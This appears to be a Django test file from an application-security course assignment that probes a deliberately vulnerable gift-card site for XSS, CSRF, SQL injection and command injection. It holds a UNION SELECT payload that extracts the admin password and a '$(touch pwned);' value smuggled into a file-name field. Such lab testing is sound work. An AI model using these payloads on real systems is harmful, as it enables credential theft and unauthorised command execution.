from django.test import TestCase
# from django.test.utils import override_settings
# from django.conf import settings
# import requests
from django.test import Client
from LegacySite.models import Card, User, Product
from django.core.files.uploadedfile import SimpleUploadedFile

# Create your tests here.

class MyTest(TestCase):
    # Django's test run with an empty database. We can populate it with
    # data by using a fixture. You can create the fixture by running:
    #    mkdir LegacySite/fixtures
    #    python manage.py dumpdata LegacySite > LegacySite/fixtures/testdata.json
    # You can read more about fixtures here:
    #    https://docs.djangoproject.com/en/4.0/topics/testing/tools/#fixture-loading
    fixtures = ["testdata.json"]

    # Assuming that your database had at least one Card in it, this
    # test should pass.
    def test_get_card(self):
        try:
            allcards = Card.objects.all()
            print("\nCARD CHECK: BEGIN test_get_card test")

            self.assertNotEqual(len(allcards), 0)
            print("CARD CHECK: PASSES,", len(allcards), "cards found\n############")
        except:
            print("CARD CHECK: FAILS, ", len(allcards), " cards found\n############")
        

    def test_initiating_users(self):

        try:
            self.client= Client()
            # print("############\nINIT: CREATE ACCOUNTS")
            self.client.post("http://127.0.0.1:8000/register.html/", data = {"uname": "test123", "pword": "test123"})
            # print("INIT: test123 created")
            self.client.post("/register.html/",data = {"uname":"test2", "pword2":"test2"})
            # print("INIT: test2 created")
            self.client.login(username='test123', password='test123')
            # login=self.client.post("/login.html/", data = {"uname":"test123", "pword2":"test123"}) ### I Wish there was a way to get this login code
            # self.= buy(product_id = 1, product_name = "NYU Apparel Card", product_image_path = "/images/product_1.jpg", recommended_price = "95", description = "Buy")
            # self.____.save()
            print("INIT: LOGIN SUCCESSFUL\n############")
        except:
             print("INIT: LOGIN FAILS")

    def test_xss(self):
        try:
            print("############\nXSS: BEGIN")            
            payload = {"director": "<script>alert('hello!')</script>"}
            status=self.client.get('/buy.html?director={}'.format(payload["director"]))
            print("XSS STATUS", status.status_code,"SUCCESSFUL\n############")
        except Exception as e:
            raise e
            print("XSS STATUS", status.status_code," FAILS")        

    def test_csrf(self):
        try:
            print("############\nCSRF: BEGIN")

            # print("CSRF: logged in")
            # payload=self.client.get('/gift.html?director=<form action ="{}" method = "POST"> <input type = "hidden" name = "amount" value = "1" /> <input type ="hidden" name ="username" value="test2"/> <input type="submit" value="button"/></form>'.format("http://127.0.0.1:8000/gift/0"))
            self.client.post("/register.html/", data = {"uname": "test123", "pword": "test123"})
            self.client.post("/register.html/",data = {"uname":"test2", "pword2":"test2"})
            self.client.login(username='test123', password='test123')
            payload = self.client.post('/gift/0',data={'username':'test2','amount':1})
                # 'http://127.0.0.1:8000/gift.html?director=<<form action="{}" method="POST"> \
                # <input type="hidden" name="amount" id ="amount" value="1"/> \
                # <input type="hidden" name="username" id = "username" value="test2"/> \
                # <input type="submit" value="buttonbuttonbutton"/> \
                # </form>'.format("http://127.0.0.1:8000/gift/0"))            
            self.assertTrue(payload.status_code,200)
            print("CSRF STATUS:", payload.status_code, "SUCCESSFUL\n############")
        except Exception as e:
            raise e
            print("CSRF STATUS:", payload.status_code, "FAILS\n!!!!!!!!!!!!!!!!!!!")

    def test_sqli(self):
        try:
            print("############\nSQLI: BEGIN")
            # temp = self.client.post("/login.html/", data = {"uname":"test123", "pword2":"test123"}) ## must actually login otherwise simply lazy object
            self.client.login(username='test123', password='test123')

            # self.assertTrue(temp.status_code,200)
            payload = { "card_id":"1", "merchant_id":"NYU Apparel Card", "customer_id":"test123","total_value":"100", "records":[{"record_type":"amount_change","amount_added":1000,"signature":"nyu'UNION SELECT password FROM LegacySite_user WHERE username = 'admin';--"}]}
            # how to create payload?
            r = self.client.post('/use.html',data=payload)
            self.assertTrue(r.status_code==200)
            print("SQLI STATUS:", r.status_code,"SUCCESSFUL\n############")

        except:
            print("SQLI STATUS:FAILS\n############")

    def test_cmdi(self):
        try:
            print("############\nCMDI: BEGIN")
            self.client.login(username='test123', password='test123')
            # Craft the payload for the command injection
            # payload = {"card_id":"1","merchant_id": "NYU Apparel Card", "customer_id": "test123", "total_value": "50", "records": [{"record_type": "amount_change", "amount_added": 2000, "signature": "; nyu"}]}
            # Make a POST request to the vulnerable view with the payload
            client=Client()
            with open("/home/vboxuser/Documents/AppSec/assignment-2-mccab22k/part1/cmdi.gftcrd","rb") as file: r = client.post("/use",{"card_supplied":"True","card_data":file,"card_fname":'$(touch pwned);'})
            # payload={'card_supplied':'False','card_data':file,'card_fname':'$(touch pwned);'}
            # r = self.client.post('/use.html', payload)
            # Assert that the response status code is 200 (indicating a successful exploit)
            print(r.status_code)
            self.assertEqual(r.status_code, 200)
        # except:
        except Exception as e:
            print("CMDI: FAILS", e)
            # raise e
